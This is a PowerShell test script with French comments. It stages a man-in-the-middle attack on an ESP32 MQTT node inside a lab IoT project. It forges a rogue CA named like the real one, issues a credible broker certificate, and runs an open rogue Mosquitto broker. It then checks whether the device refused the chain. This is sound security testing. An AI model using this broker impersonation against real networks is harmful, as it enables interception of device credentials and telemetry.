# A5 - Faux broker, attaque de l'homme du milieu (fiche, section 7.6 ; lot 4).
# Reseau du projet uniquement.
#
# L'attaquant prend la place du broker (meme IP, meme port 8883) avec un certificat
# "broker" credible : bon CN, bon SAN (IP du PC), signe par une CA pirate qui s'appelle
# elle aussi "Usine-CA". Attendu (fiche) : le noeud refuse la chaine de certification et
# ne livre ni sa telemetrie ni son identite.
#
# PREREQUIS : arreter le vrai Mosquitto 8883 avant (le port doit etre libre), puis le
# relancer apres. Le script dure -Seconds (45 par defaut) : l'ESP32 retente toutes les 10 s.
#   powershell -ExecutionPolicy Bypass -File pc\attacks\a5_fake_broker.ps1
param([int]$Seconds = 45, [string]$BrokerIP = "192.168.11.104")

$ErrorActionPreference = "Stop"
$root   = Split-Path -Parent (Split-Path -Parent $PSScriptRoot)
$out    = Join-Path $root "docs\attaques"
$ossl   = "D:\Git\usr\bin\openssl.exe"
$mosq   = "D:\IoT\Mosquitto\mosquitto.exe"
$sub    = "D:\IoT\Mosquitto\mosquitto_sub.exe"
$work   = Join-Path $env:TEMP "mini-usine-a5"          # cles pirates : hors du depot
Remove-Item $work -Recurse -Force -ErrorAction SilentlyContinue
New-Item -ItemType Directory -Force $work | Out-Null

if (Get-NetTCPConnection -LocalPort 8883 -State Listen -ErrorAction SilentlyContinue) {
    throw "Le port 8883 est occupe : arreter d'abord le vrai Mosquitto."
}

# 1. CA pirate et certificat serveur credible.
# OpenSSL ecrit ses messages d'information sur stderr : ne pas les prendre pour des erreurs.
function Invoke-Ossl {
    $ErrorActionPreference = "Continue"
    & $ossl @args 2>&1 | Out-Null
    if ($LASTEXITCODE) { throw "openssl $($args[0]) a echoue" }
}
Push-Location $work
try {
    Invoke-Ossl ecparam -name prime256v1 -genkey -noout -out rogue-ca.key
    Invoke-Ossl req -x509 -new -key rogue-ca.key -subj "/CN=Usine-CA" -days 30 -out rogue-ca.crt
    Invoke-Ossl ecparam -name prime256v1 -genkey -noout -out rogue-server.key
    Invoke-Ossl req -new -key rogue-server.key -subj "/CN=broker" -out rogue-server.csr
    Set-Content rogue-server.ext -Encoding Ascii -Value @(
        "basicConstraints=CA:FALSE", "keyUsage=digitalSignature", "extendedKeyUsage=serverAuth",
        "subjectAltName=DNS:localhost,IP:127.0.0.1,IP:$BrokerIP")
    Invoke-Ossl x509 -req -in rogue-server.csr -CA rogue-ca.crt -CAkey rogue-ca.key -CAcreateserial `
        -days 30 -extfile rogue-server.ext -out rogue-server.crt
} finally { Pop-Location }

# 2. Broker pirate : accepte tout le monde (il veut recolter des donnees).
$log = Join-Path $work "rogue.log"
$w = $work -replace '\\', '/'
Set-Content (Join-Path $work "rogue.conf") -Encoding Ascii -Value @(
    "listener 8883 0.0.0.0", "certfile $w/rogue-server.crt", "keyfile $w/rogue-server.key",
    "require_certificate false", "allow_anonymous true",
    "log_dest file $w/rogue.log", "log_type all", "connection_messages true")
$p = Start-Process $mosq -ArgumentList "-c", "$work\rogue.conf" -PassThru -WindowStyle Hidden
Start-Sleep 2

# 3. Temoin : un client qui fait confiance a la CA pirate s'y connecte (le faux broker marche).
$ok = & $sub -h localhost -p 8883 --cafile "$work\rogue-ca.crt" -t '$SYS/broker/version' -C 1 -W 5 2>&1
$temoin = if ($LASTEXITCODE -eq 0) { "connecte (version : $ok)" } else { "echec : $ok" }

Write-Host "Broker pirate actif $Seconds s : on attend les tentatives de l'ESP32 (192.168.11.100)..."
Start-Sleep $Seconds
Stop-Process -Id $p.Id -Force
Start-Sleep 1

# 4. Bilan a partir du journal du broker pirate.
$lines   = @(Get-Content $log)
$esp     = @($lines | Where-Object { $_ -match "192\.168\.11\.100" })
$tries   = @($esp | Where-Object { $_ -match "New connection from" }).Count
$tlsErr  = @($lines | Where-Object { $_ -match "OpenSSL Error|alert|certificate" })
$leaked  = @($lines | Where-Object { $_ -match "conv01|Received PUBLISH" })
$res = @(
    "A5 - Faux broker (homme du milieu)",
    "Date : $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), broker pirate sur ${BrokerIP}:8883 pendant $Seconds s",
    "Certificat pirate : CN=broker, SAN localhost/127.0.0.1/$BrokerIP, signe par une fausse 'Usine-CA'",
    "",
    "Temoin (client qui fait confiance a la CA pirate) : $temoin",
    "Tentatives de l'ESP32 vers le faux broker        : $tries",
    "Erreurs TLS cote broker pirate                   : $($tlsErr.Count)",
    "Connexions MQTT / publications obtenues de conv01: $($leaked.Count)",
    "",
    "Resultat : " + $(if ($tries -gt 0 -and $leaked.Count -eq 0) {
        "OK - l'ESP32 refuse la chaine de certification : ni CONNECT, ni identifiant, ni mesure livres."
    } elseif ($tries -eq 0) { "NON CONCLUANT - aucune tentative de l'ESP32 (allonger -Seconds ?)" }
      else { "ECHEC - l'ESP32 a parle au faux broker !" }),
    "",
    "Journal du broker pirate (lignes de l'ESP32 et erreurs TLS) :"
) + ($lines | Where-Object { $_ -match "192\.168\.11\.100|OpenSSL|alert|conv01" } | ForEach-Object { "    $_" })
New-Item -ItemType Directory -Force $out | Out-Null
[IO.File]::WriteAllLines((Join-Path $out "A5_resultats.txt"), $res, [Text.UTF8Encoding]::new($false))
$res | ForEach-Object { Write-Host $_ }
Write-Host "`nJournal : $(Join-Path $out 'A5_resultats.txt')"
Write-Host "Relancer maintenant le vrai Mosquitto 8883."
